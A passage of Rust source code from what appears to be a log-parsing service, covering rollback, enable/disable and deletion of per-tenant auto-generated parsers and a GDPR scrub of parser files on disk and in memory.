        let promote_cache_entry = build_promote_cache_from_yaml(&record.parser_yaml, &safe_name, &[]);
        self.tracked
            .write()
            .expect("forge tracked lock poisoned")
            .insert(tracked_key.clone(), record);
        self.set_promote_cache(tracked_key, promote_cache_entry);

        Ok(ParserRollbackResult {
            parser_name: safe_name,
            tenant_id: effective_tenant,
            rolled_back_to_version: target_version,
            new_revision,
            generation,
            hotswap_us,
            persisted_path: persisted_path.display().to_string(),
        })
    }

    /// Atomically disable or re-enable a tenant-scoped auto-forged parser in [`ParserRegistry`]
    /// (`< 1 ms` `ArcSwap` update) and persist its disabled marker so [`Self::load_persisted_auto_parsers`]
    /// never reactivates a disabled parser on restart.
    pub fn set_parser_disabled(
        &self,
        registry: &ParserRegistry,
        auto_parsers_dir: Option<&Path>,
        tenant_id: &str,
        parser_name: &str,
        disabled: bool,
    ) -> Result<ParserToggleResult> {
        let effective_tenant = normalize_tenant_id(tenant_id);
        let safe_tenant = sanitize_tenant_dir(&effective_tenant)?;
        let safe_name = sanitize_parser_name(parser_name)?;
        let tracked_key = (effective_tenant.clone(), safe_name.to_ascii_lowercase());

        let t_swap = Instant::now();
        let generation = if disabled {
            match registry.set_auto_parser_enabled(&effective_tenant, &safe_name, false) {
                Ok(g) => g,
                Err(_) => {
                    // Verify the parser actually exists either in tracked state or on disk.
                    let exists_tracked = self
                        .tracked
                        .read()
                        .expect("forge tracked lock poisoned")
                        .contains_key(&tracked_key);
                    let exists_disk = auto_parsers_dir.is_some_and(|dir| {
                        collect_matching_tenant_subdirs_best_effort(
                            dir,
                            &effective_tenant,
                            &safe_tenant,
                            Some(tenant_id),
                        )
                        .into_iter()
                        .any(|(_, tdir)| {
                            tdir.join(&safe_name).join(PARSER_YAML_FILENAME).is_file()
                        })
                    });
                    if !exists_tracked && !exists_disk {
                        bail!(
                            "auto-forged parser `{safe_name}` not found for tenant `{effective_tenant}`"
                        );
                    }
                    registry.generation()
                }
            }
        } else {
            match registry.set_auto_parser_enabled(&effective_tenant, &safe_name, true) {
                Ok(g) => g,
                Err(_) => {
                    // Parser was disabled across a restart (not stashed in memory): compile from
                    // tracked record or disk and hot-swap back into live routing.
                    self.reactivate_parser_from_source(
                        registry,
                        auto_parsers_dir,
                        &effective_tenant,
                        &safe_tenant,
                        &safe_name,
                    )?
                }
            }
        };
        let hotswap_us = t_swap.elapsed().as_micros().min(u128::from(u64::MAX)) as u64;

        // Persist disabled state atomically on disk across both canonical and any pre-upgrade
        // legacy mixed-case hashed directories (both `forge_meta.json` and `.disabled` marker).
        if let Some(dir) = auto_parsers_dir {
            for (_, tdir) in collect_matching_tenant_subdirs_best_effort(
                dir,
                &effective_tenant,
                &safe_tenant,
                Some(tenant_id),
            ) {
                let parser_dir = tdir.join(&safe_name);
                if parser_dir.is_dir() {
                    let marker_path = parser_dir.join(DISABLED_MARKER_FILENAME);
                    if disabled {
                        let marker_body = format!(
                            "disabled_at_ms={}\ntenant_id={}\nparser_name={}\n",
                            chrono::Utc::now().timestamp_millis(),
                            effective_tenant,
                            safe_name
                        );
                        atomic_write_bytes(&marker_path, marker_body.as_bytes())?;
                    } else if marker_path.exists() {
                        let _ = fs::remove_file(&marker_path);
                    }

                    let meta_path = parser_dir.join(FORGE_META_FILENAME);
                    if meta_path.is_file() {
                        if let Ok(raw) = fs::read_to_string(&meta_path) {
                            if let Ok(mut meta) = serde_json::from_str::<ForgePersistedMeta>(&raw) {
                                meta.disabled = disabled;
                                let bytes = serde_json::to_vec_pretty(&meta)
                                    .context("failed to serialize forge_meta.json")?;
                                atomic_write_bytes(&meta_path, &bytes)?;
                            }
                        }
                    }
                }
            }
        }

        if let Some(rec) = self
            .tracked
            .write()
            .expect("forge tracked lock poisoned")
            .get_mut(&tracked_key)
        {
            rec.disabled = disabled;
        }

        Ok(ParserToggleResult {
            parser_name: safe_name,
            tenant_id: effective_tenant,
            disabled,
            generation,
            hotswap_us,
        })
    }

    fn reactivate_parser_from_source(
        &self,
        registry: &ParserRegistry,
        auto_parsers_dir: Option<&Path>,
        effective_tenant: &str,
        safe_tenant: &str,
        safe_name: &str,
    ) -> Result<u64> {
        let tracked = self.get_tracked_record_for_tenant(effective_tenant, safe_name);
        let (yaml_text, meta) = if let Some(dir) = auto_parsers_dir {
            let found_disk = collect_matching_tenant_subdirs_best_effort(
                dir,
                effective_tenant,
                safe_tenant,
                None,
            )
            .into_iter()
            .find_map(|(_, tdir)| {
                let parser_dir = tdir.join(safe_name);
                let yaml_path = parser_dir.join(PARSER_YAML_FILENAME);
                yaml_path.is_file().then_some((parser_dir, yaml_path))
            });
            if let Some((parser_dir, yaml_path)) = found_disk {
                let text = fs::read_to_string(&yaml_path)
                    .with_context(|| format!("failed to read {}", yaml_path.display()))?;
                let meta: Option<ForgePersistedMeta> =
                    fs::read_to_string(parser_dir.join(FORGE_META_FILENAME))
                        .ok()
                        .and_then(|s| serde_json::from_str(&s).ok());
                (text, meta)
            } else if let Some(ref rec) = tracked {
                (rec.parser_yaml.clone(), None)
            } else {
                bail!(
                    "auto-forged parser `{safe_name}` not found for tenant `{effective_tenant}`"
                );
            }
        } else if let Some(ref rec) = tracked {
            (rec.parser_yaml.clone(), None)
        } else {
            bail!("auto-forged parser `{safe_name}` not found for tenant `{effective_tenant}`");
        };

        let parsed_yaml: ParserYaml =
            serde_yaml::from_str(&yaml_text).context("invalid parser.yaml")?;
        let compiled = compile_vrl_safe(&parsed_yaml.parser_vrl)
            .map_err(|e| anyhow!("safe VRL 0.38 compile failed on re-enable: {e}"))?;

        let source_type = meta
            .as_ref()
            .map(|m| m.source_type.clone())
            .or_else(|| tracked.as_ref().map(|r| r.source_type.clone()))
            .or_else(|| parsed_yaml.match_values.first().cloned())
            .unwrap_or_else(|| {
                safe_name
                    .strip_suffix("_ocsf")
                    .unwrap_or(safe_name)
                    .to_string()
            });
        let fingerprints = meta
            .as_ref()
            .map(|m| m.fingerprints.clone())
            .filter(|v| !v.is_empty())
            .or_else(|| tracked.as_ref().map(|r| r.fingerprints.clone()))
            .unwrap_or_default();
        let baseline_opt = meta
            .as_ref()
            .filter(|m| !m.baseline_unmapped_keys.is_empty())
            .map(|m| m.baseline_unmapped_keys.iter().cloned().collect());
        let is_builtin_override = meta.as_ref().is_some_and(|m| m.is_builtin_override);

        let mut match_values = parsed_yaml.match_values.clone();
        if !match_values.iter().any(|m| m == &source_type) {
            match_values.push(source_type);
        }
        if is_builtin_override {
            if let Some(builtin_info) = registry
                .get_global_parser_info(safe_name)
                .filter(|info| !info.auto_forged && info.tenant_scope.is_none())
            {
                for alias in &builtin_info.match_values {
                    if !match_values.iter().any(|m| m.eq_ignore_ascii_case(alias)) {
                        match_values.push(alias.clone());
                    }
                }
            }
        }

        let primary_fp = fingerprints.first().map(String::as_str);
        let lowered_program = compile_vrl_program_with_safe_fallback(&parsed_yaml.parser_vrl, compiled);
        let gen = lowered_program.and_then(|program| registry.try_hot_swap_compiled_vrl_program_with_metadata(
                safe_name,
                program,
                parsed_yaml.parser_vrl.len(),
                Some(parsed_yaml.parser_vrl.as_bytes()),
                &parsed_yaml.ocsf_version,
                &match_values,
                primary_fp,
                HotSwapParserMetadata {
                    tenant_scope: Some(effective_tenant.to_string()),
                    category: parsed_yaml.category.or_else(|| Some("auto_forged".to_string())),
                    vendor: parsed_yaml.vendor,
                    product: parsed_yaml.product,
                    auto_forged: true,
                    is_pipeline: false,
                    baseline_unmapped_keys: baseline_opt,
                    baseline_warmup_events: None,
                    allow_tenant_builtin_override: is_builtin_override,
                    ocsf_auto_normalize: parsed_yaml.ocsf_auto_normalize,
                },
            ))
            .map_err(|e| anyhow!("re-enable hot-swap refused: {e}"))?;
        for extra_fp in fingerprints.iter().skip(1) {
            let _ = registry.bind_fingerprint_for_tenant(effective_tenant, extra_fp, safe_name);
        }
        Ok(gen)
    }

    /// Atomically unload a tenant-scoped auto-forged parser from [`ParserRegistry`] (`< 1 ms`
    /// `ArcSwap`), remove it from tracked state, and delete its active directory on disk while
    /// preserving the immutable `.revisions/` audit archive.
    pub fn delete_parser(
        &self,
        registry: &ParserRegistry,
        auto_parsers_dir: Option<&Path>,
        tenant_id: &str,
        parser_name: &str,
    ) -> Result<ParserDeleteResult> {
        let effective_tenant = normalize_tenant_id(tenant_id);
        let safe_tenant = sanitize_tenant_dir(&effective_tenant)?;
        let safe_name = sanitize_parser_name(parser_name)?;
        let tracked_key = (effective_tenant.clone(), safe_name.to_ascii_lowercase());

        let t_swap = Instant::now();
        let generation = registry.remove_auto_parser(&effective_tenant, &safe_name);
        let removed_from_registry = generation.is_some();
        let hotswap_us = t_swap.elapsed().as_micros().min(u128::from(u64::MAX)) as u64;

        let removed_tracked = self
            .tracked
            .write()
            .expect("forge tracked lock poisoned")
            .remove(&tracked_key)
            .is_some();
        self.set_promote_cache(tracked_key, None);

        let mut removed_from_disk = false;
        if let Some(dir) = auto_parsers_dir {
            let _rev_guard = self
                .revision_lock
                .lock()
                .expect("forge revision lock poisoned");
            for (_, tenant_dir) in collect_matching_tenant_subdirs_best_effort(
                dir,
                &effective_tenant,
                &safe_tenant,
                Some(tenant_id),
            ) {
                let parser_dir = tenant_dir.join(&safe_name);
                if parser_dir.exists() {
                    fs::remove_dir_all(&parser_dir).with_context(|| {
                        format!(
                            "failed to remove auto parser directory {}",
                            parser_dir.display()
                        )
                    })?;
                    removed_from_disk = true;
                    // Best-effort prune empty tenant directory (ignored if other parsers remain).
                    let _ = fs::remove_dir(&tenant_dir);
                }
            }
            if effective_tenant == DEFAULT_TENANT_ID {
                let legacy_dir = dir.join(&safe_name);
                if legacy_dir.join(PARSER_YAML_FILENAME).is_file() {
                    fs::remove_dir_all(&legacy_dir).with_context(|| {
                        format!(
                            "failed to remove legacy auto parser directory {}",
                            legacy_dir.display()
                        )
                    })?;
                    removed_from_disk = true;
                }
            }
        }

        if !removed_from_registry && !removed_tracked && !removed_from_disk {
            bail!(
                "auto-forged parser `{safe_name}` not found for tenant `{effective_tenant}`"
            );
        }

        Ok(ParserDeleteResult {
            parser_name: safe_name,
            tenant_id: effective_tenant,
            removed_from_registry,
            removed_from_disk,
            generation,
            hotswap_us,
        })
    }

    /// P0-09 Part A: GDPR scrub helper for in-memory tracked forged parsers AND local
    /// `<auto_parsers_dir>` active, legacy flat, `.staged/` drafts, `.revisions/` immutable
    /// archives, and `.drift_blocked.json` for `tenant_id`.
    ///
    /// Deterministically sanitizes embedded golden samples and applies `scrub` so no subject PII
    /// outlives a GDPR erasure pass in parser YAML, IR metadata, staged drafts, or archived revisions.
    /// Fails closed on any unreadable or malformed on-disk artifact.
    pub fn scrub_tenant_parser_artifacts_for_gdpr(
        &self,
        auto_parsers_dir: Option<&Path>,
        tenant_id: &str,
        scrub: &dyn Fn(&mut String) -> bool,
    ) -> Result<usize> {
        let effective_tenant = normalize_tenant_id(tenant_id);
        let mut scrubbed = 0usize;

        {
            let mut tracked = self
                .tracked
                .write()
                .expect("forge tracked lock poisoned");
            for ((tid, _), rec) in tracked.iter_mut() {
                if !tid.eq_ignore_ascii_case(&effective_tenant) {
                    continue;
                }
                if !rec.parser_yaml.is_empty() {
                    let (mut clean_yaml, mut changed) =
                        ocsf_forge::vrl_compiler::sanitize_parser_yaml_goldens(
                            &rec.parser_yaml,
                            Some(scrub),
                        )
                        .with_context(|| {
                            format!(
                                "GDPR scrub failed parsing tracked YAML for ({}, {})",
                                rec.tenant_id, rec.parser_name
                            )
                        })?;
                    if scrub(&mut clean_yaml) {
                        changed = true;
                    }
                    if changed {
                        rec.yaml_sha256 =
                            crate::ingest::enrich::sha256_hex(clean_yaml.as_bytes());
                        rec.parser_yaml = clean_yaml;
                        scrubbed += 1;
                    }
                }
                if let Some(ref mut ir) = rec.ir {
                    let mut ir_changed = false;
                    for g in &mut ir.golden_samples {
                        let clean = ocsf_forge::vrl_compiler::sanitize_golden_sample_raw(&g.raw);
                        if clean != g.raw {
                            g.raw = clean;
                            ir_changed = true;
                        }
                        if scrub(&mut g.raw) {
                            ir_changed = true;
                        }
                    }
                    if ir_changed {
                        scrubbed += 1;
                    }
                }
                if let Some(ref mut reason) = rec.last_drift_blocked_reason {
                    if scrub(reason) {
                        scrubbed += 1;
                    }
                }
                for err_line in &mut rec.last_drift_regression_errors {
                    if scrub(err_line) {
                        scrubbed += 1;
                    }
                }
            }
        }
        // Also scrub in-memory drift-blocked diagnostics for `effective_tenant`.
        {
            let mut blocked = self
                .drift_blocked
                .write()
                .expect("forge drift_blocked lock poisoned");
            for ((t, _p), st) in blocked.iter_mut() {
                if normalize_tenant_id(t) != effective_tenant {
                    continue;
                }
                let mut changed = scrub(&mut st.reason);
                for err_line in &mut st.regression_errors {
                    if scrub(err_line) {
                        changed = true;
                    }
                }
                if changed {
                    scrubbed += 1;
                }
            }
        }

        if let Some(dir) = auto_parsers_dir {
            let _rev_guard = self
                .revision_lock
                .lock()
                .expect("forge revision lock poisoned");
            scrubbed += scrub_auto_parsers_dir_for_gdpr(dir, &effective_tenant, scrub)?;
        }

        Ok(scrubbed)
    }
}

fn scrub_json_strings_for_gdpr(
    val: &mut serde_json::Value,
    scrub: &dyn Fn(&mut String) -> bool,
) -> bool {
    let mut changed = false;
    match val {
        serde_json::Value::String(s) => {
            if scrub(s) {
                changed = true;
            }
        }
        serde_json::Value::Array(arr) => {
            for item in arr.iter_mut() {
                if scrub_json_strings_for_gdpr(item, scrub) {
                    changed = true;
                }
            }
        }
        serde_json::Value::Object(map) => {
            for v in map.values_mut() {
                if scrub_json_strings_for_gdpr(v, scrub) {
                    changed = true;
                }
            }
        }
        _ => {}
    }
    changed
}

/// P0-09 Part A + NEW-P3-01: Scrub active `parser.yaml` / `forge_meta.json`, legacy flat
/// `<dir>/<parser>/`, staged drafts `.staged/`, archived `.revisions/` YAML & metadata files
/// (recomputing `yaml_hash` and `yaml_bytes` atomically from final persisted bytes), and
/// `.drift_blocked.json` for `tenant_id`. Fails closed on any unreadable or malformed file.
pub fn scrub_auto_parsers_dir_for_gdpr(
    auto_parsers_dir: &Path,
    tenant_id: &str,
    scrub: &dyn Fn(&mut String) -> bool,
) -> Result<usize> {
    if !auto_parsers_dir.exists() {
        return Ok(0);
    }
    let effective_tenant = normalize_tenant_id(tenant_id);
    let safe_tenant = sanitize_tenant_dir(&effective_tenant)?;
    let mut scrubbed = 0usize;

    // Returns `(changed, Some(final_yaml))` when file exists; `(false, None)` ONLY on `NotFound`.
    // Fails closed on unreadable/non-UTF8/malformed YAML files (`P0-09`).
    let scrub_yaml_file = |path: &Path| -> Result<(bool, Option<String>)> {
        let raw_yaml = match fs::read_to_string(path) {
            Ok(s) => s,
            Err(err) if err.kind() == std::io::ErrorKind::NotFound => return Ok((false, None)),
            Err(err) => {
                return Err(anyhow!(
                    "GDPR scrub failed reading parser YAML {}: {err}",
                    path.display()
                ));
            }
        };
        let (mut clean, mut changed) =
            ocsf_forge::vrl_compiler::sanitize_parser_yaml_goldens(&raw_yaml, Some(scrub))
                .with_context(|| {
                    format!(
                        "GDPR scrub failed parsing malformed parser YAML {}",
                        path.display()
                    )
                })?;
        // Defense-in-depth: also scrub any remaining literal subject bytes outside `samples:`
        // (for example in YAML comments or metadata fields) and verify the result stays valid YAML.
        if scrub(&mut clean) {
            serde_yaml::from_str::<serde_yaml::Value>(&clean).with_context(|| {
                format!(
                    "GDPR scrub produced invalid YAML after redaction for {}",
                    path.display()
                )
            })?;
            changed = true;
        }
        if changed {
            atomic_write_bytes(path, clean.as_bytes())?;
        }
        Ok((changed, Some(clean)))
    };

    // Scrubs JSON metadata files fail-closed; when `expected_yaml_stats` is `Some((bytes, hash))`,
    // reconciles `yaml_bytes` & `yaml_hash` (plus any `yaml_len` / `yaml_sha256` aliases) against
    // the final persisted YAML bytes atomically (`NEW-P3-01`).
    let scrub_meta_json_file = |path: &Path,
                                expected_yaml_stats: Option<(usize, &str)>|
     -> Result<bool> {
        let raw_json = match fs::read_to_string(path) {
            Ok(s) => s,
            Err(err) if err.kind() == std::io::ErrorKind::NotFound => return Ok(false),
            Err(err) => {
                return Err(anyhow!(
                    "GDPR scrub failed reading metadata file {}: {err}",
                    path.display()
                ));
            }
        };
        let mut val = serde_json::from_str::<serde_json::Value>(&raw_json).with_context(|| {
            format!(
                "GDPR scrub failed parsing malformed JSON metadata {}",
                path.display()
            )
        })?;
        let mut changed = false;
        if let Some(goldens) = val
            .pointer_mut("/ir/golden_samples")
            .and_then(|v| v.as_array_mut())
        {
            for item in goldens.iter_mut() {
                if let Some(raw_val) = item
                    .get("raw")
                    .and_then(|v| v.as_str().map(str::to_owned))
                {
                    let mut clean = ocsf_forge::vrl_compiler::sanitize_golden_sample_raw(&raw_val);
                    let mut c = clean != raw_val;
                    if scrub(&mut clean) {
                        c = true;
                    }
                    if c {
                        if let Some(obj) = item.as_object_mut() {
                            obj.insert("raw".to_string(), serde_json::Value::String(clean));
                            changed = true;
                        }
                    }
                }
            }
        }
        if let Some(verif) = val.get_mut("verification") {
            if ocsf_forge::types::scrub_verification_json_value(verif, scrub) {
                changed = true;
            }
        }
        if let Some(verif_json) = val.get_mut("verification_json") {
            if ocsf_forge::types::scrub_verification_json_value(verif_json, scrub) {
                changed = true;
            }
        }
        if let Some(ir_val) = val.get_mut("ir") {
            if scrub_json_strings_for_gdpr(ir_val, scrub) {
                changed = true;
            }
        }
        // P0-09: Also scrub persisted legacy fingerprint previews & drift error previews if they
        // contain any subject marker.
        for key in [
            "fingerprint",
            "fingerprints",
            "last_drift_regression_errors",
            "last_drift_blocked_reason",
        ] {
            if let Some(field_val) = val.get_mut(key) {
                if scrub_json_strings_for_gdpr(field_val, scrub) {
                    changed = true;
                }
            }
        }
        if let Some((final_len, final_hash)) = expected_yaml_stats {
            if let Some(obj) = val.as_object_mut() {
                let len_val = serde_json::json!(final_len);
                let hash_val = serde_json::Value::String(final_hash.to_string());
                if obj.get("yaml_bytes") != Some(&len_val) {
                    obj.insert("yaml_bytes".to_string(), len_val.clone());
                    changed = true;
                }
                if obj.get("yaml_hash") != Some(&hash_val) {
                    obj.insert("yaml_hash".to_string(), hash_val.clone());
                    changed = true;
                }
                if obj.contains_key("yaml_len") && obj.get("yaml_len") != Some(&len_val) {
                    obj.insert("yaml_len".to_string(), len_val);
                    changed = true;
                }
                if obj.contains_key("yaml_sha256") && obj.get("yaml_sha256") != Some(&hash_val) {
                    obj.insert("yaml_sha256".to_string(), hash_val);
                    changed = true;
                }
            }
        }
        if changed {
            let bytes = serde_json::to_vec_pretty(&val)?;
            atomic_write_bytes(path, &bytes)?;
        }
        Ok(changed)
    };

    let scrub_parser_dir = |pdir: &Path, scrubbed: &mut usize| -> Result<()> {
        for ent in fs::read_dir(pdir)
            .with_context(|| format!("GDPR scrub failed reading parser dir {}", pdir.display()))?
        {
            let fpath = ent?.path();
            if !fpath.is_file() {
                continue;
            }
            let fname = fpath
                .file_name()
                .and_then(|s| s.to_str())
                .unwrap_or_default();
            if fname.ends_with(".yaml") || fname.ends_with(".yml") {
                if scrub_yaml_file(&fpath)?.0 {
                    *scrubbed += 1;
                }
            } else if fname.ends_with(".json") {
                if scrub_meta_json_file(&fpath, None)? {
                    *scrubbed += 1;
                }
            }
        }
        Ok(())
    };

    let scrub_revision_parser_dir = |pdir: &Path, scrubbed: &mut usize| -> Result<()> {
        let mut yaml_files: Vec<(Option<u64>, PathBuf)> = Vec::new();
        let mut other_json_files: Vec<PathBuf> = Vec::new();
        for rev_ent in fs::read_dir(pdir)
            .with_context(|| format!("GDPR scrub failed reading revision dir {}", pdir.display()))?
        {
            let rpath = rev_ent?.path();
            if !rpath.is_file() {
                continue;
            }
            let fname = rpath
                .file_name()
                .and_then(|s| s.to_str())
                .unwrap_or_default();
            if fname.ends_with(".yaml") || fname.ends_with(".yml") {
                yaml_files.push((parse_revision_yaml_filename(fname), rpath));
            } else if fname.ends_with(".json") {
                other_json_files.push(rpath);
            }
        }
        yaml_files.sort_by(|a, b| a.1.cmp(&b.1));
        other_json_files.sort();
        let mut handled_meta_paths: HashSet<PathBuf> = HashSet::new();
        for (version_opt, ypath) in yaml_files {
            let (yaml_changed, final_yaml_opt) = scrub_yaml_file(&ypath)?;
            if yaml_changed {
                *scrubbed += 1;
            }
            if let (Some(version), Some(final_yaml)) = (version_opt, final_yaml_opt.as_deref()) {
                let meta_path = pdir.join(format!("v{version}.meta.json"));
                let final_len = final_yaml.len();
                let final_hash = yaml_content_hash(final_yaml);
                if meta_path.exists() {
                    handled_meta_paths.insert(meta_path.clone());
                    if scrub_meta_json_file(&meta_path, Some((final_len, &final_hash)))? {
                        *scrubbed += 1;
                    }
                }
            }
        }
        for jpath in other_json_files {
            if handled_meta_paths.contains(&jpath) {
                continue;
            }
            if scrub_meta_json_file(&jpath, None)? {
                *scrubbed += 1;
            }
        }
        Ok(())
    };

    // Helper: collect BOTH the canonical `<root>/<safe_tenant>` directory AND any pre-upgrade
    // legacy mixed-case hashed directory (`<root>/<safe_prefix>_<8hex>`, e.g. `acme_<hash>` for
    // `"Acme"`) whose persisted metadata matches `effective_tenant` (or lacks conflicting
    // `tenant_id` metadata), so GDPR erasure never leaves PII in legacy mixed-case directories.
    let safe_prefix: String = {
        let clean: String = effective_tenant
            .chars()
            .map(|c| {
                if c.is_ascii_alphanumeric() || c == '_' || c == '-' {
                    c.to_ascii_lowercase()
                } else {
                    '_'
                }
            })
            .collect();
        let trimmed_clean = clean.trim_matches(|c| c == '_' || c == '-');
        if trimmed_clean.len() > 80 {
            trimmed_clean[..80].to_string()
        } else {
            trimmed_clean.to_string()
        }
    };
    let collect_matching_tenant_subdirs = |root: &Path| -> Result<Vec<(String, PathBuf)>> {
        let mut matched: Vec<(String, PathBuf)> = Vec::new();
        let mut seen: HashSet<String> = HashSet::new();
        let canonical_dir = root.join(&safe_tenant);
        if canonical_dir.is_dir() {
            seen.insert(safe_tenant.clone());
            matched.push((safe_tenant.clone(), canonical_dir));
        }
        let legacy_prefix = format!("{safe_prefix}_");
        for ent in fs::read_dir(root)
            .with_context(|| format!("GDPR scrub failed reading root dir {}", root.display()))?
        {
            let path = ent?.path();
            if !path.is_dir() {
                continue;
            }
            let top_name = path
                .file_name()
                .and_then(|s| s.to_str())
                .unwrap_or_default();
            if seen.contains(top_name)
                || top_name.starts_with('.')
                || top_name == crate::ingest::pipeline_control::PIPELINES_SUBDIR
            {
                continue;
            }
            let Some(hex_suffix) = top_name.strip_prefix(&legacy_prefix) else {
                continue;
            };
            if hex_suffix.len() != 8 || !hex_suffix.bytes().all(|b| b.is_ascii_hexdigit()) {
                continue;
            }
            // Inspect immediate and nested `.json` metadata files to confirm tenant ownership.
            let mut saw_any_tenant_meta = false;
            let mut saw_matching_tenant = false;
            let mut inspect_json_tenant = |jpath: &Path| -> Result<()> {
                let raw = fs::read_to_string(jpath).with_context(|| {
                    format!(
                        "GDPR scrub failed reading legacy tenant metadata {}",
                        jpath.display()
                    )
                })?;
                let val = serde_json::from_str::<serde_json::Value>(&raw).with_context(|| {
                    format!(
                        "GDPR scrub failed parsing legacy tenant metadata {}",
                        jpath.display()
                    )
                })?;
                if let Some(tid) = val.get("tenant_id").and_then(|v| v.as_str()) {
                    saw_any_tenant_meta = true;
                    if normalize_tenant_id(tid) == effective_tenant {
                        saw_matching_tenant = true;
                    }
                }
                Ok(())
            };
            for sub in fs::read_dir(&path)
                .with_context(|| format!("GDPR scrub failed reading candidate dir {}", path.display()))?
            {
                let spath = sub?.path();
                if spath.is_file()
                    && spath
                        .extension()
                        .and_then(|e| e.to_str())
                        .is_some_and(|e| e.eq_ignore_ascii_case("json"))
                {
                    inspect_json_tenant(&spath)?;
                } else if spath.is_dir() {
                    for leaf in fs::read_dir(&spath).with_context(|| {
                        format!(
                            "GDPR scrub failed reading candidate parser dir {}",
                            spath.display()
                        )
                    })? {
                        let lpath = leaf?.path();
                        if lpath.is_file()
                            && lpath
                                .extension()
                                .and_then(|e| e.to_str())
                                .is_some_and(|e| e.eq_ignore_ascii_case("json"))
                        {
                            inspect_json_tenant(&lpath)?;
                        }
                    }
                }
            }
            if saw_matching_tenant || !saw_any_tenant_meta {
                seen.insert(top_name.to_string());
                matched.push((top_name.to_string(), path));
            }
        }
        matched.sort_by(|a, b| a.0.cmp(&b.0));
        Ok(matched)
    };

    // 1. Canonical (and any legacy mixed-case hashed) active tenant parser directories:
    //    `<dir>/<safe_tenant>/<parser>/`
    let matched_active_dirs = collect_matching_tenant_subdirs(auto_parsers_dir)?;
    let matched_active_names: HashSet<String> = matched_active_dirs
        .iter()
        .map(|(n, _)| n.clone())
        .collect();
    for (_, active_tenant_dir) in &matched_active_dirs {
        for ent in fs::read_dir(active_tenant_dir).with_context(|| {
            format!(
                "GDPR scrub failed reading active tenant dir {}",
                active_tenant_dir.display()
            )
        })? {
            let pdir = ent?.path();
            if pdir.is_dir() {
                scrub_parser_dir(&pdir, &mut scrubbed)?;
            } else if pdir.is_file() {
                let fname = pdir
                    .file_name()
                    .and_then(|s| s.to_str())
                    .unwrap_or_default();
                if fname.ends_with(".yaml") || fname.ends_with(".yml") {
                    if scrub_yaml_file(&pdir)?.0 {
                        scrubbed += 1;
                    }
                } else if fname.ends_with(".json") {
                    if scrub_meta_json_file(&pdir, None)? {
                        scrubbed += 1;
                    }
                }
            }
        }
    }

    // 2. Legacy flat parser directories: `<dir>/<parser>/parser.yaml` (`P0-09`)
    for ent in fs::read_dir(auto_parsers_dir).with_context(|| {
        format!(
            "GDPR scrub failed reading auto_parsers_dir {}",
            auto_parsers_dir.display()
        )
    })? {
        let path = ent?.path();
        if !path.is_dir() {
            continue;
        }
        let top_name = path
            .file_name()
            .and_then(|s| s.to_str())
            .unwrap_or_default();
        if top_name.starts_with('.')
            || top_name == crate::ingest::pipeline_control::PIPELINES_SUBDIR
            || matched_active_names.contains(top_name)
        {
            continue;
        }
        let flat_yaml = path.join(PARSER_YAML_FILENAME);
        let flat_meta = path.join(FORGE_META_FILENAME);
        if !flat_yaml.exists() && !flat_meta.exists() {
            continue;
        }
        let owner_tenant = if flat_meta.exists() {
            let raw_meta = fs::read_to_string(&flat_meta).with_context(|| {
                format!(
                    "GDPR scrub failed reading legacy flat metadata {}",
                    flat_meta.display()
                )
            })?;
            let meta_val =
                serde_json::from_str::<serde_json::Value>(&raw_meta).with_context(|| {
                    format!(
                        "GDPR scrub failed parsing malformed legacy flat metadata {}",
                        flat_meta.display()
                    )
                })?;
            meta_val
                .get("tenant_id")
                .and_then(|v| v.as_str())
                .map(normalize_tenant_id)
                .unwrap_or_else(|| DEFAULT_TENANT_ID.to_string())
        } else {
            DEFAULT_TENANT_ID.to_string()
        };
        if owner_tenant == effective_tenant {
            scrub_parser_dir(&path, &mut scrubbed)?;
        }
    }

    // 3. Staged drafts: `<dir>/.staged/<safe_tenant>/<parser>/...` (plus any legacy mixed-case
    //    hashed tenant dir and legacy flat `.staged/<parser>/` for the default tenant, `P0-09`).
    let staged_root = auto_parsers_dir.join(STAGED_SUBDIR);
    if staged_root.is_dir() {
        let matched_staged_dirs = collect_matching_tenant_subdirs(&staged_root)?;
        let matched_staged_names: HashSet<String> = matched_staged_dirs
            .iter()
            .map(|(n, _)| n.clone())
            .collect();
        for (_, staged_tenant_dir) in &matched_staged_dirs {
            for ent in fs::read_dir(staged_tenant_dir).with_context(|| {
                format!(
                    "GDPR scrub failed reading staged tenant dir {}",
                    staged_tenant_dir.display()
                )
            })? {
                let pdir = ent?.path();
                if pdir.is_dir() {
                    scrub_parser_dir(&pdir, &mut scrubbed)?;
                } else if pdir.is_file() {
                    let fname = pdir
                        .file_name()
                        .and_then(|s| s.to_str())
                        .unwrap_or_default();
                    if fname.ends_with(".yaml") || fname.ends_with(".yml") {
                        if scrub_yaml_file(&pdir)?.0 {
                            scrubbed += 1;
                        }
                    } else if fname.ends_with(".json") {
                        if scrub_meta_json_file(&pdir, None)? {
                            scrubbed += 1;
                        }
                    }
                }
            }
        }
        if effective_tenant == DEFAULT_TENANT_ID {
            for ent in fs::read_dir(&staged_root).with_context(|| {
                format!(
                    "GDPR scrub failed reading staged root {}",
                    staged_root.display()
                )
            })? {
                let path = ent?.path();
                if !path.is_dir() {
                    continue;
                }
                let top_name = path
                    .file_name()
                    .and_then(|s| s.to_str())
                    .unwrap_or_default();
                if matched_staged_names.contains(top_name) {
                    continue;
                }
                if path.join(PARSER_YAML_FILENAME).exists() {
                    scrub_parser_dir(&path, &mut scrubbed)?;
                }
            }
        }
    }

    // 4. Archived revisions: `<dir>/.revisions/<safe_tenant>/<parser>/v*.yaml` & `v*.meta.json`
    //    (plus any legacy mixed-case hashed tenant dir and legacy flat `<dir>/.revisions/<parser>/`
    //    for the default tenant).
    let rev_root = auto_parsers_dir.join(REVISIONS_SUBDIR);
    if rev_root.is_dir() {
        let matched_rev_dirs = collect_matching_tenant_subdirs(&rev_root)?;
        let matched_rev_names: HashSet<String> = matched_rev_dirs
            .iter()
            .map(|(n, _)| n.clone())
            .collect();
        for (_, rev_tenant_dir) in &matched_rev_dirs {
            for ent in fs::read_dir(rev_tenant_dir).with_context(|| {
                format!(
                    "GDPR scrub failed reading revisions tenant dir {}",
                    rev_tenant_dir.display()
                )
            })? {
                let pdir = ent?.path();
                if pdir.is_dir() {
                    scrub_revision_parser_dir(&pdir, &mut scrubbed)?;
                }
            }
        }
        if effective_tenant == DEFAULT_TENANT_ID {
            for ent in fs::read_dir(&rev_root).with_context(|| {
                format!(
                    "GDPR scrub failed reading revisions root {}",
                    rev_root.display()
                )
            })? {
                let pdir = ent?.path();
                if !pdir.is_dir() {
                    continue;
                }
                let top_name = pdir
                    .file_name()
                    .and_then(|s| s.to_str())
                    .unwrap_or_default();
                if matched_rev_names.contains(top_name) {
